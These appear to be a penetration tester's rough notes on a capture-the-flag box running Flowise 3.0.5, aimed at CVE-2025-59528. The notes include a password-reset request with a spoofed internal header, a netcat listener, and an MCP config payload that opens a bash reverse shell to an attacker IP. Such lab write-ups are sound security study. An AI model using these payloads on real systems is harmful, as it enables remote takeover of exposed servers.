- Upon curling the website "silentium.htb" we find listed at the bottom of the page:

```
<script src="/assets/app.js" defer></script>
```

- Visiting this it returns the full source:

```
// Wait for DOM to load
document.addEventListener("DOMContentLoaded", () => {

  // Navbar scroll behavior
  const nav = document.getElementById("nav");
  window.addEventListener("scroll", () => {
    if (window.scrollY > 60) {
      nav.classList.add("bg-white/95", "backdrop-blur", "shadow-sm");
    } else {
      nav.classList.remove("bg-white/95", "backdrop-blur", "shadow-sm");
    }
  });

  // Calculator logic
  function calc(amount, term, rate = 4.5) {
    const r = rate / 100 / 12;

    // Safety guard
    if (r === 0 || term === 0) return 0;

    return (
      amount * r * Math.pow(1 + r, term)
    ) / (
      Math.pow(1 + r, term) - 1
    );
  }

  const amount = document.getElementById("amount");
  const term = document.getElementById("term");
  const monthly = document.getElementById("monthly");
  const amountLabel = document.getElementById("amountLabel");
  const termLabel = document.getElementById("termLabel");

  function update() {
    const a = Number(amount.value);
    const t = Number(term.value);

    amountLabel.textContent = `$${a.toLocaleString()}`;
    termLabel.textContent = t;
    monthly.textContent = `$${calc(a, t).toFixed(2)}`;
  }

  amount.addEventListener("input", update);
  term.addEventListener("input", update);

  // Initial render
  update();
});
```

- We test to see if we can return the same on the staging vhost.

```
curl http://staging.silentium.htb/assets/app.js
<!DOCTYPE html>
<html lang="en">
    <head>
        <title>Flowise - Build AI Agents, Visually</title>
        <link rel="icon" href="favicon.ico" />
        <!-- Meta Tags-->
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1" />
        <meta name="theme-color" content="#2296f3" />
        <meta name="title" content="Flowise - Build AI Agents, Visually" />
        <meta
            name="description"
            content="Open source generative AI development platform for building AI agents, LLM orchestration, and more"
        />
        <link rel="manifest" href="manifest.json" />
        <link rel="apple-touch-icon" href="logo192.png" />
        <meta name="keywords" content="react, material-ui, workflow automation, llm, artificial-intelligence" />
        <meta name="author" content="FlowiseAI" />
        <!-- Open Graph / Facebook -->
        <meta property="og:locale" content="en_US" />
        <meta property="og:type" content="website" />
        <meta property="og:url" content="https://flowiseai.com/" />
        <meta property="og:site_name" content="flowiseai.com" />
        <meta property="og:title" content="Flowise - Build AI Agents, Visually" />
        <meta
            property="og:description"
            content="Open source generative AI development platform for building AI agents, LLM orchestration, and more"
        />
        <!-- Twitter -->
        <meta property="twitter:card" content="summary_large_image" />
        <meta property="twitter:url" content="https://twitter.com/FlowiseAI" />
        <meta property="twitter:title" content="Flowise - Build AI Agents, Visually" />
        <meta
            property="twitter:description"
            content="Open source generative AI development platform for building AI agents, LLM orchestration, and more"
        />
        <meta name="twitter:creator" content="@FlowiseAI" />

        <link rel="preconnect" href="https://fonts.gstatic.com" />
        <link
            href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&family=Poppins:wght@400;500;600;700&family=Roboto:wght@400;500;700&display=swap"
            rel="stylesheet"
        />
        <script>
            ;(function (w, r) {
                w._rwq = r
                w[r] =
                    w[r] ||
                    function () {
                        ;(w[r].q = w[r].q || []).push(arguments)
                    }
            })(window, 'rewardful')
        </script>
        <script async src="https://r.wdfl.co/rw.js" data-rewardful="9a3a26"></script>
      <script type="module" crossorigin src="/assets/index-C6GKaUTA.js"></script>
      <link rel="stylesheet" crossorigin href="/assets/index-9xw-RjBM.css">
    </head>

    <body>
        <noscript>You need to enable JavaScript to run this app.</noscript>
        <div id="root"></div>
        <div id="portal"></div>
        <script>
            if (global === undefined) {
                var global = window
            }
        </script>
    </body>
</html>
```



/assets/index-C6GKaUTA.js




http://staging.silentium.htb/api/v1/version

version	"3.0.5"

Hypothesis: CVE-2025-59528


```
The Flowise 3.0.5 exploit targets CVE-2025-59528, a critical remote code execution (RCE) vulnerability with a CVSS score of 10.0 that allows attackers to execute arbitrary JavaScript code on the server. 

Vulnerability Details

Root Cause: The flaw resides in the CustomMCP node, where user-provided mcpServerConfig input is passed directly to the Function() constructor without proper validation. 
Exploitation: Attackers can send a crafted HTTP POST request to the /api/v1/node-load-method/customMCP endpoint to inject malicious payloads, granting full system access via Node.js modules like child_process and fs. 
Impact: Successful exploitation leads to full system compromise, enabling file system access, data exfiltration, and execution of OS-level commands without user interaction. 
Current Status and Mitigation

Active Exploitation: Security firm VulnCheck detected the first in-the-wild exploitation on April 6, 2026, with approximately 12,000 to 15,000 instances exposed on the public internet. 
Patch: The vulnerability was fixed in Flowise version 3.0.6 (released in September 2025), with the latest version currently being 3.1.1. 
Action Required: Organizations must immediately upgrade to version 3.0.6 or later and restrict public network access to their Flowise APIs to mitigate the threat. 

```



ben@silentium.htb

curl -X POST http://staging.silentium.htb/api/v1/account/forgot-password \        
     -H "Content-Type: application/json" \
     -H "x-request-from: internal" \
     -d '{"user":{"email":"ben@silentium.htb"}}'


start a listener:

nc lv -c 4444

We need to find the MCPServer

```
{
  "mcpServers": {
    "pwn": {
      "command": "node",
      "args": [
        "-e",
        "require('child_process').exec('bash -c \"bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1\"')"
      ]
    }
  }
}
```


Command structure from flowise:

https://docs.flowiseai.com/tutorials/tools-and-mcp

```
{
  "command": "npx",
  "args": [
    "-y",
    "@modelcontextprotocol/server-sequential-thinking"
  ]
}
```

```
{
  "command": "docker",
  "args": [
    "run",
    "-i",
    "--rm",
    "mcp/sequentialthinking"
  ]
}
```
